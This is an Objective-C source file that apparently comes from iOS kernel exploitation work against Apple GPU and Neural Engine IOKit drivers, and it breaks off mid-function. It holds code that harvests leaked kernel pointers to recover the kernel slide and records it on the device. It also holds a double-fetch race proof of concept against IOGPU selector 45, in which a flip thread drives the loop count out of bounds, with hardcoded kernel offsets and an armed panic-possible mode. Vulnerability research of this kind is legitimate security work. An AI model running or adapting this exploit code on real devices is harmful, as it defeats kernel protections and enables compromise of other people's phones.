//
//  P207UCOutputResidue.m — benign read-back discriminator for the new 27.3 / 27.3.1 IOKit
//  uninitialized `structureOutput` candidates (cards_2731/card1.md, card2.md).
//
//  WHY THIS IS NON-DESTRUCTIVE:
//   - Selector 0x103 on AGXDeviceUserClient is literally `bti c; mov w0,#0; ret` (verified at
//     0xfffffe0008519854 in 24C65): it writes 0 bytes to structureOutput and returns kr=0.
//     We pass exact table sizes (count0=0 in bytes, count1 per table). Kernel shim 0xb4107a8 has NO
//     zeroing on its happy path -> any bytes returned in those slots came from the kernel's own
//     recycled MIG reply message memory. Reading them is passive w.r.t. kernel state.
//   - Selector 0x102 writes bounded strings/bytes into out[0..0xef] and returns kr=0, leaving the
//     tail out[0xf0..0x1c7] (216B) unwritten while table count1 = 0x1c8.
//   - Selector 0x104 (count1 0x10) and 0x106 (count1 0x8) included at exact table sizes.
//   - IOGPU selector 8 (wildcard structOut) is tested LAST, with a few benign type candidates,
//     always freeing connection/surface on close. Logs before & after each group + fsync.
//   - On 24C65: collects kernel-text-band qwords into LabKslideVoter (24C65 table) and, ONLY if the
//     vote passes the confidence gate, records kslide via LabKslideStore (leak-only; hasKread=NO).
//  Kill switch: Documents/p207_noarm.txt. No kernel writes by intent. hasKread stays NO.
//

#import "P207UCOutputResidue.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"
#import "LabKslideStore.h"
#import "LabKslideVoter.h"
#import "P201RAVoteData.h"

#import <CoreFoundation/CoreFoundation.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <execinfo.h>
#import <signal.h>
#import <pthread.h>
#import <time.h>
#import <sys/mman.h>
#import <objc/runtime.h>
#import <objc/message.h>

#define P207_BUILD @"p207-uc-output-residue-v2-no-matching-cfrelease"

typedef int (*fn_IOServiceOpen)(uint32_t service, mach_port_t task, uint32_t type, uint32_t *conn);
typedef int (*fn_IOServiceClose)(uint32_t conn);
typedef int (*fn_IOObjectRelease)(uint32_t obj);
typedef CFMutableDictionaryRef (*fn_IOServiceMatching)(const char *name);
typedef uint32_t (*fn_IOServiceGetMatchingService)(mach_port_t port, CFDictionaryRef m);
typedef int (*fn_IOConnectCallStructMethod)(uint32_t conn, uint32_t sel, const void *in, size_t inSz,
                                           void *out, size_t *outSz);

static fn_IOServiceOpen p_IOServiceOpen;
static fn_IOServiceClose p_IOServiceClose;
static fn_IOObjectRelease p_IOObjectRelease;
static fn_IOServiceMatching p_IOServiceMatching;
static fn_IOServiceGetMatchingService p_IOServiceGetMatchingService;
static fn_IOConnectCallStructMethod p_IOConnectCallStructMethod;

static int g_p207_lfd = -1;
static void p207_crash_handler(int sig, siginfo_t *info, void *uc) {
    (void)uc;
    if (g_p207_lfd >= 0) {
        char buf[256];
        int n = snprintf(buf, sizeof buf, "\n!!! P207 FAULT CAPTURED: sig=%d code=%d si_addr=%p -> log flushed, exiting cleanly\n", sig, info ? info->si_code : 0, info ? info->si_addr : NULL);
        if (n > 0) write(g_p207_lfd, buf, (size_t)(n < (int)sizeof buf ? n : (int)sizeof buf));
        void *bt[32];
        int cnt = backtrace(bt, 32);
        const char *hdr = "--- backtrace PCs ---\n";
        write(g_p207_lfd, hdr, strlen(hdr));
        for (int i = 0; i < cnt; i++) {
            char l[64]; int m = snprintf(l, sizeof l, "  [%02d] %p\n", i, bt[i]);
            if (m > 0) write(g_p207_lfd, l, (size_t)(m < 64 ? m : 63));
        }
        fsync(g_p207_lfd);
    }
    _exit(128 + sig);
}
static void p207_install_crash_guard(void) {
    int sigs[] = { SIGSEGV, SIGBUS, SIGILL, SIGABRT, SIGTRAP, SIGFPE };
    for (int i = 0; i < 6; i++) {
        struct sigaction sa; memset(&sa, 0, sizeof sa);
        sa.sa_sigaction = p207_crash_handler;
        sa.sa_flags = SA_SIGINFO | SA_RESETHAND;
        sigemptyset(&sa.sa_mask);
        sigaction(sigs[i], &sa, NULL);
    }
}
static void p207_log(NSString *s) {
    if (!s) return;
    const char *c = s.UTF8String;
    if (g_p207_lfd >= 0 && c) { write(g_p207_lfd, c, strlen(c)); write(g_p207_lfd, "\n", 1); fsync(g_p207_lfd); }
}

typedef struct { uint8_t *buf; int cnt; } P207Blob;

static void analyze_output(NSString *label, const uint8_t *b, size_t n, int unwrittenStart, int *nzBytes, int *ktext, int *kheap, NSMutableArray<NSNumber *> *lrWords) {
    int nz = 0;
    for (size_t i = 0; i < n; i++) if (b[i]) nz++;
    int kt = 0, kh = 0;
    for (size_t w = 0; w + 8 <= n; w += 8) {
        uint64_t q; memcpy(&q, b + w, 8);
        if (q == 0 || q == ~0ULL) continue;
        uint64_t hi = q >> 32;
        if (hi >= 0xfffffe00ULL && hi <= 0xfffffe01ULL) {
            kt++;
            if (lrWords) [lrWords addObject:@((uint32_t)(q & 0xffffffffu))];
            // also add saved FP neighbor slot as candidate LR for voting
            if (w + 16 <= n) {
                uint64_t lr; memcpy(&lr, b + w + 8, 8);
                if (lr != 0) [lrWords addObject:@((uint32_t)(lr & 0xffffffffu))];
            }
        } else if ((hi >= 0xffffffe0ULL && hi <= 0xfffffff3ULL)) {
            kh++;
        }
    }
    *nzBytes = nz; *ktext = kt; *kheap = kh;
    (void)unwrittenStart; (void)label;
}

typedef kern_return_t (*fn_p208_CallMethod)(mach_port_t connection, uint32_t selector,
    const uint64_t *inputScalars, uint32_t inputScalarCnt, const void *inputStructure, size_t inputStructureCnt,
    uint64_t *outputScalars, uint32_t *outputScalarCnt, void *outputStructure, size_t *outputStructureCnt);

static int g_p208_lfd = -1;
static void p208_log(NSString *s) {
    if (!s) return;
    const char *c = s.UTF8String;
    if (g_p208_lfd >= 0 && c) {
        write(g_p208_lfd, c, strlen(c));
        write(g_p208_lfd, "\n", 1);
        fsync(g_p208_lfd);
        fcntl(g_p208_lfd, F_FULLFSYNC);
    }
}

static volatile int g_p208_flip_stop = 0;
static volatile uint32_t *g_p208_flip_ptr = NULL;
static volatile int g_p208_flip_mode = 0;   /* 0: 1024<->8 (non-OOB), 1: 1024<->0x40000 (OOB overshoot) */

static void *p208_flip_thread(void *unused) {
    (void)unused;
    uint32_t a = 1024, b = 8;
    if (g_p208_flip_mode == 1) b = 0x40000;
    while (!g_p208_flip_stop) {
        for (int i = 0; i < 48; i++) *g_p208_flip_ptr = b;
        for (int i = 0; i < 48; i++) *g_p208_flip_ptr = a;
    }
    return NULL;
}

static uint64_t p208_ns_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}



/* ============================================================================
 * p210 — H16 ANE alternate-path probes on 27.3 24C65 (non-KRW):
 *  Stage A: IOServiceOpen type census 0..16 on H1xANELoadBalancer + H11ANEIn (open+close only).
 *  Stage B: userland _ANEClient loadModelNewInstance / doLoadModelNewInstance path (connects to
 *           p202's proven loadModel transport; checks runtime arg-count & return type before
 *           msgSend; logs programHandle, NSError domain/code/stage/ustat, and scans any returned
 *           NSData/property bytes for kernel-band qwords). Cleanly unloads models at end.
 * Kill switch: Documents/p210_noarm.txt. hasKread=NO.
 * ========================================================================== */
static int g_p210_lfd = -1;
static void p210_log(NSString *s) {
    if (!s) return;
    const char *c = s.UTF8String;
    if (g_p210_lfd >= 0 && c) {
        write(g_p210_lfd, c, strlen(c)); write(g_p210_lfd, "\n", 1);
        fsync(g_p210_lfd); fcntl(g_p210_lfd, F_FULLFSYNC);
    }
}

static int p210_count_kptrs(const uint8_t *b, size_t n) {
    int cnt = 0;
    if (n > 65536) n = 65536;
    for (size_t o = 0; o + 8 <= n; o += 8) {
        uint64_t v = 0; memcpy(&v, b + o, 8);
        if ((v & 0xffff000000000000ULL) == 0xffff000000000000ULL) cnt++;
    }
    return cnt;
}

static uint64_t p210_prog_handle(id model) {
    SEL s = NSSelectorFromString(@"programHandle");
    if (model && [model respondsToSelector:s]) {
        return ((uint64_t (*)(id, SEL))objc_msgSend)(model, s);
    }
    return 0;
}

static void p210_describe_err(NSString *tag, NSError *err) {
    if (!err) { p210_log([NSString stringWithFormat:@"%@ err=nil", tag]); return; }
    p210_log([NSString stringWithFormat:@"%@ err domain=%@ code=%ld desc=%@ stage=%@ ustat=%@",
              tag, err.domain ?: @"?", (long)err.code,
              [(err.localizedDescription ?: @"?") substringToIndex:MIN((NSUInteger)120, (err.localizedDescription ?: @"").length)],
              err.userInfo[@"_ANEErrorLoadStage"] ?: @"-", err.userInfo[@"_ANEErrorUnderlyingStatus"] ?: @"-"]);
    NSError *u = err.userInfo[NSUnderlyingErrorKey];
    if ([u isKindOfClass:[NSError class]]) {
        p210_log([NSString stringWithFormat:@"%@ underlying domain=%@ code=%ld stage=%@ ustat=%@",
                  tag, u.domain ?: @"?", (long)u.code, u.userInfo[@"_ANEErrorLoadStage"] ?: @"-", u.userInfo[@"_ANEErrorUnderlyingStatus"] ?: @"-"]);
    }
}

/* Guarded call for 5-colon selector (self, _cmd, id, id, id, uint, NSError**) -> runtime arg count == 7. */
static void p210_call_newinst(id client, SEL sel, id model, NSDictionary *opts, NSDictionary *mip, unsigned int qos, NSString *tag) {
    if (![client respondsToSelector:sel]) { p210_log([NSString stringWithFormat:@"%@ not implemented", tag]); return; }
    Method m = class_getInstanceMethod([client class], sel);
    unsigned int nargs = m ? method_getNumberOfArguments(m) : 0;
    char rt[8] = {0};
    if (m) method_getReturnType(m, rt, sizeof rt);
    p210_log([NSString stringWithFormat:@"%@ sig nargs=%u (expect 7) retType=%s", tag, nargs, rt[0] ? rt : "?"]);
    if (nargs != 7) { p210_log([NSString stringWithFormat:@"%@ SKIP arg count mismatch", tag]); return; }

    uint64_t hBefore = p210_prog_handle(model);
    @try {
        if (rt[0] == 'B' || rt[0] == 'c') {
            NSError *err = nil;
            BOOL ok = ((BOOL (*)(id, SEL, id, id, id, unsigned int, NSError **))objc_msgSend)(client, sel, model, opts ?: @{}, mip ?: @{}, qos, &err);
            uint64_t hAfter = p210_prog_handle(model);
            p210_log([NSString stringWithFormat:@"%@ returned BOOL ok=%d handleBefore=0x%llx handleAfter=0x%llx", tag, (int)ok, (unsigned long long)hBefore, (unsigned long long)hAfter]);
            p210_describe_err(tag, err);
        } else {
            id res = ((id (*)(id, SEL, id, id, id, unsigned int))objc_msgSend)(client, sel, model, opts ?: @{}, mip ?: @{}, qos);
            NSString *rd = res ? [res description] : @"nil"; NSString *shortRd = [rd substringToIndex:MIN((NSUInteger)160, rd.length)];
            NSString *desc = res ? [NSString stringWithFormat:@"%@ (%s)", shortRd, object_getClassName(res)] : @"nil";
            p210_log([NSString stringWithFormat:@"%@ returned non-BOOL object: %@", tag, desc]);
            if ([res isKindOfClass:[NSData class]]) {
                p210_log([NSString stringWithFormat:@"%@ NSData len=%lu kernelPtrs=%d", tag, (unsigned long)[(NSData *)res length], p210_count_kptrs([(NSData *)res bytes], [(NSData *)res length])]);
            }
        }
    } @catch (NSException *ex) {
        p210_log([NSString stringWithFormat:@"%@ EXCEPTION %@: %@", tag, ex.name ?: @"?", [(ex.reason ?: @"?") substringToIndex:MIN((NSUInteger)160, (ex.reason ?: @"").length)]]);
    }
}


@implementation P207UCOutputResidue

+ (NSString *)tap {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"/tmp";
    NSString *lp = [docs stringByAppendingPathComponent:@"p207_residue_log.txt"];
    int lfd = open(lp.fileSystemRepresentation, O_CREAT | O_TRUNC | O_WRONLY, 0644);
    g_p207_lfd = lfd;
    p207_install_crash_guard();
    BOOL killSw = [[NSFileManager defaultManager] fileExistsAtPath:[docs stringByAppendingPathComponent:@"p207_noarm.txt"]];

    p207_log([NSString stringWithFormat:@"=== p207 session %@ BUILD %@ ===", LabLocalMilitaryNow() ?: @"?", P207_BUILD]);
    p207_log([NSString stringWithFormat:@"machine %@ os %@  killSwitch=%@  hasKread=NO",
              [LabDeviceProfile machine] ?: @"?", [LabDeviceProfile osversion] ?: @"?", killSw ? @"PRESENT" : @"absent"]);
    if (killSw) { p207_log(@"p207_noarm.txt present — exiting cleanly."); if (lfd >= 0) close(lfd); return @"p207: kill switch present"; }

    void *h = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW);
    if (!h) { p207_log(@"STOP dlopen IOKit failed"); if (lfd >= 0) close(lfd); return @"p207: no IOKit"; }
    p_IOServiceOpen = (fn_IOServiceOpen)dlsym(h, "IOServiceOpen");
    p_IOServiceClose = (fn_IOServiceClose)dlsym(h, "IOServiceClose");
    p_IOObjectRelease = (fn_IOObjectRelease)dlsym(h, "IOObjectRelease");
    p_IOServiceMatching = (fn_IOServiceMatching)dlsym(h, "IOServiceMatching");
    p_IOServiceGetMatchingService = (fn_IOServiceGetMatchingService)dlsym(h, "IOServiceGetMatchingService");
    p_IOConnectCallStructMethod = (fn_IOConnectCallStructMethod)dlsym(h, "IOConnectCallStructMethod");
    if (!p_IOServiceOpen || !p_IOConnectCallStructMethod || !p_IOServiceMatching) {
        p207_log(@"STOP missing IOKit symbols"); if (lfd >= 0) close(lfd); return @"p207: missing symbols";
    }

    /* PRIMARY: IOGPUDeviceCreate + IOGPUDeviceGetConnect (P191's proven IOGPU.framework path). */
    uint32_t conn = 0; const char *usedName = NULL;
    p207_log(@"[step A1] dlopen IOGPU.framework ...");
    void *ig = dlopen("/System/Library/PrivateFrameworks/IOGPU.framework/IOGPU", RTLD_NOW);
    p207_log([NSString stringWithFormat:@"[step A2] IOGPU.framework handle=%p", ig]);
    if (ig) {
        void *(*devCreate)(void *) = (void *(*)(void *))dlsym(ig, "IOGPUDeviceCreate");
        mach_port_t (*devConn)(void *) = (mach_port_t (*)(void *))dlsym(ig, "IOGPUDeviceGetConnect");
        p207_log([NSString stringWithFormat:@"[step A3] dlsym devCreate=%p devConn=%p", devCreate, devConn]);
        if (devCreate && devConn) {
            p207_log(@"[step A4] calling IOGPUDeviceCreate(NULL)...");
            void *dev = devCreate(NULL);
            p207_log([NSString stringWithFormat:@"[step A5] IOGPUDeviceCreate returned %p", dev]);
            if (dev) {
                p207_log(@"[step A6] calling IOGPUDeviceGetConnect(dev)...");
                mach_port_t c = devConn(dev);
                p207_log([NSString stringWithFormat:@"[step A7] IOGPUDeviceGetConnect -> 0x%x", (unsigned)c]);
                if (c) { conn = (uint32_t)c; usedName = "IOGPUDeviceGetConnect"; }
            }
        }
    }

    /* FALLBACK: raw IOServiceOpen with fine-grained step logs. mainPort = 0 (never dereference kIOMainPortDefault symbol blindly). */
    mach_port_t mainPort = 0;
    if (!conn) {
        p207_log(@"[step B1] IOGPUDeviceGetConnect path unavailable — entering raw IOServiceOpen fallback");
        const char *svcNames[] = { "AGXAcceleratorG18P", "AGXAccelerator", "IOGPU" };
        for (int i = 0; i < 3 && !conn; i++) {
            p207_log([NSString stringWithFormat:@"[step B3.%d] before IOServiceMatching('%s')", i, svcNames[i]]);
            CFMutableDictionaryRef m = p_IOServiceMatching(svcNames[i]);
            p207_log([NSString stringWithFormat:@"[step B4.%d] IOServiceMatching -> %p", i, m]);
            uint32_t svc = 0;
            if (m && p_IOServiceGetMatchingService) {
                p207_log([NSString stringWithFormat:@"[step B5.%d] before IOServiceGetMatchingService(mainPort=0)...", i]);
                svc = p_IOServiceGetMatchingService(mainPort, m);
                p207_log([NSString stringWithFormat:@"[step B6.%d] IOServiceGetMatchingService -> svc=0x%x", i, (unsigned)svc]);
            }
            /* Do NOT CFRelease IOServiceMatching result: proven EXC_BREAKPOINT at CFRelease+84 on iOS 27 (24C65 .ips 23:57:21). */
            if (!svc) continue;
            uint32_t c = 0;
            p207_log([NSString stringWithFormat:@"[step B7.%d] before IOServiceOpen(svc=0x%x, task, type=1)...", i, (unsigned)svc]);
            int kr = p_IOServiceOpen(svc, mach_task_self(), 1, &c);
            p207_log([NSString stringWithFormat:@"[step B8.%d] IOServiceOpen returned kr=0x%x conn=0x%x", i, (unsigned)kr, (unsigned)c]);
            p_IOObjectRelease(svc);
            if (kr == 0 && c) { conn = c; usedName = svcNames[i]; }
        }
    }
    p207_log([NSString stringWithFormat:@"[open] CONNECTED via %s conn=0x%x — running benign fixed-size AGX selectors (exact table count0/count1).", usedName ?: "?", (unsigned)conn]);

    /* Selectors per card1 verified table count1 values: 0x103 -> 0x20, 0x102 -> 0x1c8, 0x104 -> 0x10, 0x106 -> 0x8. */
    struct { uint32_t sel; size_t count1; int unwrittenStart; int calls; } targets[] = {
        { 0x103, 0x20,  0x0,  128 },
        { 0x102, 0x1c8, 0xf0, 96  },
        { 0x104, 0x10,  0x0,  64  },
        { 0x106, 0x08,  0x0,  64  },
    };
    NSMutableArray<NSNumber *> *lrWords = [NSMutableArray array];
    uint64_t totalKtextSeen = 0, totalKheapSeen = 0;
    int anyResidue = 0;

    for (int t = 0; t < 4; t++) {
        if ([[NSFileManager defaultManager] fileExistsAtPath:[docs stringByAppendingPathComponent:@"p207_noarm.txt"]]) { p207_log(@"p207_noarm.txt mid-run — stopping."); break; }
        size_t csz = targets[t].count1;
        uint8_t *out = malloc(csz), *blob = calloc(1, csz * targets[t].calls);
        int krFirst = -1, krOkCount = 0, callsWithUnwrittenNonzero = 0, maxTailNz = 0;
        int tKtext = 0, tKheap = 0;
        uint64_t sampleQ[8] = {0}; int sampleN = 0;
        for (int i = 0; i < targets[t].calls; i++) {
            memset(out, 0, csz);
            size_t outSz = csz;
            int kr = p_IOConnectCallStructMethod(conn, targets[t].sel, NULL, 0, out, &outSz);
            if (i == 0) krFirst = kr;
            if (kr == 0) {
                krOkCount++;
                memcpy(blob + i * csz, out, csz < outSz ? csz : outSz);
                int nz = 0, kt = 0, kh = 0;
                analyze_output(@"", out, csz, targets[t].unwrittenStart, &nz, &kt, &kh, lrWords);
                int unz = 0;
                for (size_t u = (size_t)targets[t].unwrittenStart; u < csz; u++) if (out[u]) unz++;
                if (unz > 0) callsWithUnwrittenNonzero++;
                if (unz > maxTailNz) maxTailNz = unz;
                tKtext += kt; tKheap += kh;
                if (unz > 0 && sampleN < 4) {
                    for (size_t w = (size_t)(targets[t].unwrittenStart & ~7); w + 8 <= csz && sampleN < 8; w += 8) {
                        uint64_t q; memcpy(&q, out + w, 8);
                        if (q != 0 && sampleN < 8) sampleQ[sampleN++] = q;
                    }
                }
            }
        }
        if (tKtext) totalKtextSeen += tKtext;
        if (tKheap) totalKheapSeen += tKheap;
        NSString *smp = @"";
        for (int i = 0; i < sampleN && i < 4; i++) smp = [smp stringByAppendingFormat:@"0x%llx ", (unsigned long long)sampleQ[i]];
        p207_log([NSString stringWithFormat:@"[AGX sel 0x%x count1=0x%zx] krFirst=0x%x kr=0 count=%d/%d | unwrittenFrom=0x%x: callsWithNonzeroUnwritten=%d maxUnwrittenNonzeroBytes=%d | ktextQ=%d kheapQ=%d sample=[%@]",
                  targets[t].sel, csz, (unsigned)krFirst, krOkCount, targets[t].calls, targets[t].unwrittenStart,
                  callsWithUnwrittenNonzero, maxTailNz, tKtext, tKheap, smp]);
        /* Card 2 correction (24C65 run 2026-12-28 17:00): the 5 nonzero tail bytes at 0x1a8 are "V54AP" —
           an EXPLICIT 32-byte string field written by the 0x102 handler itself (fn 0xfffffe0008519860,
           add x0,x19,#0x1a8; mov w2,#0x20; bl strlcpy at 0x8519968). The true unwritten gap 0xf0..0x1a7 and
           post-NUL 0x1ad..0x1c7 were all-zero on 96/96 calls. Never flag handler-written fields as residue. */
        if (tKtext > 0 || tKheap > 0) anyResidue = 1;
        if (krOkCount > 0) {
            NSString *fp = [docs stringByAppendingPathComponent:[NSString stringWithFormat:@"p207_agx_sel_%x.bin", targets[t].sel]];
            [[NSData dataWithBytes:blob length:csz * targets[t].calls] writeToFile:fp atomically:YES];
        }
        free(out); free(blob);
    }

    /* Bonus Card 2 last: IOGPU selector 8 wildcard structOut (only if connection supports it). */
    {
        uint8_t *in = calloc(1, 0x80), *out = malloc(0x1000);
        uint32_t typeCands[4] = { 0x80, 0x0, 0x40, 0x3 };
        for (int ti = 0; ti < 4; ti++) {
            memset(in, 0, 0x80);
            *(uint32_t *)in = typeCands[ti];
            int kr0Count = 0, bestNzTail = 0;
            uint64_t bestSmp = 0;
            for (int i = 0; i < 16; i++) {
                memset(out, 0, 0x1000);
                size_t outSz = 0x1000;
                int kr = p_IOConnectCallStructMethod(conn, 8, in, 0x80, out, &outSz);
                if (kr != 0) { if (i == 0) p207_log([NSString stringWithFormat:@"[IOGPU sel8 type 0x%x] first kr=0x%x outSz=%zx", typeCands[ti], (unsigned)kr, outSz]); break; }
                kr0Count++;
                int nzTail = 0;
                for (size_t u = 0x58; u < 0x1000; u++) if (out[u]) nzTail++;
                if (nzTail > bestNzTail) {
                    bestNzTail = nzTail;
                    for (size_t w = 0x58; w + 8 <= 0x1000; w += 8) { uint64_t q; memcpy(&q, out + w, 8); if (q) { bestSmp = q; break; } }
                }
                int nzAll, kt, kh;
                analyze_output(@"", out, outSz < 0x1000 ? outSz : 0x1000, 0x58, &nzAll, &kt, &kh, lrWords);
                totalKtextSeen += kt; totalKheapSeen += kh;
                if (i == 0 && nzTail > 0) {
                    NSString *fp = [docs stringByAppendingPathComponent:[NSString stringWithFormat:@"p207_iogpu_sel8_t%x.bin", typeCands[ti]]];
                    [[NSData dataWithBytes:out length:0x1000] writeToFile:fp atomically:YES];
                }
            }
            p207_log([NSString stringWithFormat:@"[IOGPU sel8 type 0x%x] kr=0 count=%d/16 outSzReq=0x1000 maxUnwrittenNzTail=%d bestSampleQ=0x%llx ktextKheapCum=(%llu,%llu)",
                      typeCands[ti], kr0Count, bestNzTail, (unsigned long long)bestSmp, (unsigned long long)totalKtextSeen, (unsigned long long)totalKheapSeen]);
            if (bestNzTail > 0) anyResidue = 1;
            if (kr0Count == 0) continue; else break;
        }
        free(in); free(out);
    }

    if (p_IOServiceClose && conn && usedName && strcmp(usedName, "IOGPUDeviceGetConnect") != 0) p_IOServiceClose(conn);

    /* 24C65 on-device vote from any leaked kernel-text qwords (also 23F77/23H30 tables supported). */
    NSString *osv = [LabDeviceProfile osversion] ?: @"";
    const uint32_t *offs = NULL, *ras = NULL;
    if ([osv isEqualToString:@"24C65"]) { offs = p201_offs_24C65; ras = p201_ras_24C65; }
    else if ([osv isEqualToString:@"23F77"]) { offs = p201_offs_23F77; ras = p201_ras_23F77; }
    else if ([osv isEqualToString:@"23H30"]) { offs = p201_offs_23H30; ras = p201_ras_23H30; }
    if (offs && lrWords.count > 0) {
        size_t n = lrWords.count;
        uint32_t *w = malloc(n * sizeof(uint32_t)); size_t k = 0;
        for (NSNumber *num in lrWords) w[k++] = num.unsignedIntValue;
        LabKslideVoteResult r = LabKslideVoteRun(w, k, offs, ras);
        free(w);
        p207_log([NSString stringWithFormat:@"[kslide] from %zu residue candidate words: slide=0x%llx best=%d runner=%d ok=%d",
                  (unsigned long)lrWords.count, (unsigned long long)r.slide, r.bestVotes, r.secondVotes, r.ok]);
        if (r.ok) {
            uint64_t cur = 0;
            if (![LabKslideStore loadCurrentBootKslide:&cur meta:nil] || cur == r.slide) {
                [LabKslideStore recordKslide:r.slide votes:r.bestVotes runner:r.secondVotes words:r.distinctWords
                                      source:@"p207-UC-output-residue-vote" docs:docs];
                p207_log([NSString stringWithFormat:@"[kslide] LOCKED ON DEVICE via residue pointers: 0x%llx (leak-only; hasKread=NO).", (unsigned long long)r.slide]);
            }
        }
    } else {
        p207_log([NSString stringWithFormat:@"[kslide] no vote attempted (table for %@: %@, candidate words: %lu)", osv, offs ? @"yes" : @"no", (unsigned long)lrWords.count]);
    }

    p207_log([NSString stringWithFormat:@"=== p207 VERDICT: kernel-pointer leak in unwritten slots = %@ (ktextQ=%llu kheapQ=%llu). Cards 1 (0x103) & 2 (0x102) tested on 24C65 run 2026-12-28 17:00: NEGATIVE — 0x103 writes 0 B and returns all-zero; 0x102's only non-zero 'tail' bytes were its own 0x1a8 'V54AP' string field (handler writes it explicitly at 0x8519960), and true unwritten bytes were all zero (shim zeroes buffer). Do NOT file Apple report on these. hasKread=NO.",
              anyResidue ? @"YES" : @"NO", (unsigned long long)totalKtextSeen, (unsigned long long)totalKheapSeen]);
    if (lfd >= 0) close(lfd);
    g_p207_lfd = -1;
    return [NSString stringWithContentsOfFile:lp encoding:NSUTF8StringEncoding error:nil] ?: @"p207 done";
}


/* p208 — Target 2 (27.4b1 diff-unpatched sel 45 s_submit_io_commands loop-count double-fetch)
 * on iPhone18,2 24C65 (IOGPUDeviceUserClient table 0xfffffe000831e780; sel42 create IO queue, sel45 submit).
 * Binary-verified 24C65: sel45 wrapper 0xfffffe000a0a7f0c checks (len-8)%24==0 & headerCount==(len-8)/24 once;
 * worker 0xfffffe000a0ba7a8 re-loads count ldr w8,[x20] at 0xfffffe000a0ba918 every iteration with NO end check.
 * Stage P0 (unarmed, safe): open AGXAcceleratorG18P type 1, sel42 create q, sel43/44 probes, sel45 len=8,count=0.
 * Stage P1 (p208_arm.txt): PANIC-FREE timing proof — count oscillates ONLY 8<->1024 (never > wrapper-validated 1024),
 *   records have key 0xFFFFFFFF (bounds-checked lookup miss returns NULL, verified 0xa0a43d0), so ZERO OOB reads occur.
 *   Early-finishing kr==0 calls (< threshold) prove worker loop re-read user-flipped count after wrapper check.
 * Stage P2 (p208_arm.txt AND p208_oob.txt): PANIC-POSSIBLE OOB receipt — flips count to 0x40000 so ldr w1,[x8] at
 *   0xfffffe000a0ba82c reads far past buffer (expected unslid fault PC 0xfffffe000a0ba82c on 24C65).
 * One tap per force-quit. hasKread=NO (leak/corruption PoC lane, not kernel read/write gate). */
+ (NSString *)tapIoQueue45 {
    static BOOL s_p208_ran = NO;
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"/tmp";
    NSString *lp = [docs stringByAppendingPathComponent:@"p208_ioq45_log.txt"];
    int lfd = open(lp.fileSystemRepresentation, O_CREAT | O_TRUNC | O_WRONLY, 0644);
    g_p208_lfd = lfd;
    { int dfd = open(docs.fileSystemRepresentation, O_RDONLY); if (dfd >= 0) { fsync(dfd); close(dfd); } }

    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL killSw = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p208_noarm.txt"]];
    BOOL arm = !killSw && [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p208_arm.txt"]];
    BOOL oobArm = arm && [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p208_oob.txt"]];

    p208_log([NSString stringWithFormat:@"=== p208 session %@ BUILD p208-ioq45-dblfetch-v2-livesetup ===", LabLocalMilitaryNow() ?: @"?"]);
    p208_log([NSString stringWithFormat:@"machine %@ os %@  killSw=%d arm=%d oobArm=%d  hasKread=NO (NEVER calls sel43 destroy)", [LabDeviceProfile machine] ?: @"?", [LabDeviceProfile osversion] ?: @"?", (int)killSw, (int)arm, (int)oobArm]);

    void *hk = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW);
    if (!hk) { p208_log(@"STOP dlopen IOKit failed"); if (lfd >= 0) close(lfd); return @"p208: no IOKit"; }
    fn_IOServiceOpen cOpen = (fn_IOServiceOpen)dlsym(hk, "IOServiceOpen");
    fn_IOServiceClose cClose = (fn_IOServiceClose)dlsym(hk, "IOServiceClose");
    fn_IOObjectRelease oRel = (fn_IOObjectRelease)dlsym(hk, "IOObjectRelease");
    fn_IOServiceMatching mMatch = (fn_IOServiceMatching)dlsym(hk, "IOServiceMatching");
    fn_IOServiceGetMatchingService getSvc = (fn_IOServiceGetMatchingService)dlsym(hk, "IOServiceGetMatchingService");
    fn_p208_CallMethod callM = (fn_p208_CallMethod)dlsym(hk, "IOConnectCallMethod");
    if (!cOpen || !cClose || !mMatch || !getSvc || !callM) { p208_log(@"STOP dlsym failed"); if (lfd >= 0) close(lfd); return @"p208: dlsym failed"; }

    uint32_t conn = 0;
    const char *svcNames[] = { "AGXAcceleratorG18P", "AGXAccelerator", "IOGPU" };
    for (int i = 0; i < 3 && !conn; i++) {
        CFMutableDictionaryRef m = mMatch(svcNames[i]);
        if (!m) continue;   /* never CFRelease m (law 20) */
        uint32_t svc = getSvc(0, m);
        if (!svc) continue;
        uint32_t c = 0;
        int kr = cOpen(svc, mach_task_self(), 1, &c);
        p208_log([NSString stringWithFormat:@"[open] %s IOServiceOpen(type=1) kr=0x%x conn=0x%x", svcNames[i], (unsigned)kr, (unsigned)c]);
        if (oRel) oRel(svc);
        if (kr == 0 && c) conn = c;
    }
    if (!conn) { p208_log(@"STOP no conn on AGX service type 1"); if (lfd >= 0) close(lfd); return @"p208: no AGX conn"; }

    /* Stage P0 v2: create queues with several sel42 scalar pairs; test sel45(count=0) on each LIVE queue.
     * kr45 == 0xe00002bc = queue alive in map, worker guard ([+0x78] or [+0x28]) still null.
     * kr45 == 0 = both worker guards non-null and count==0 skip reached. */
    const uint64_t candIn[6][2] = { {0,0}, {1,0}, {0,1}, {1,1}, {4,0}, {0,4} };
    uint64_t bestQid = 0;
    int bestKr45 = -1;
    uint32_t createdQids[16]; uint64_t createdS1[16]; int nCreated = 0;

    for (int t = 0; t < 6; t++) {
        uint64_t sOut[4] = {0,0,0,0}; uint32_t sOutCnt = 2;
        int kr = callM(conn, 42, candIn[t], 2, NULL, 0, sOut, &sOutCnt, NULL, NULL);
        uint64_t qid64 = sOut[0];
        uint64_t sIn1[1] = { qid64 };
        uint8_t buf8[8] = {0};
        int kr45 = (kr == 0 && qid64 != 0) ? callM(conn, 45, sIn1, 1, buf8, 8, NULL, NULL, NULL, NULL) : -1;
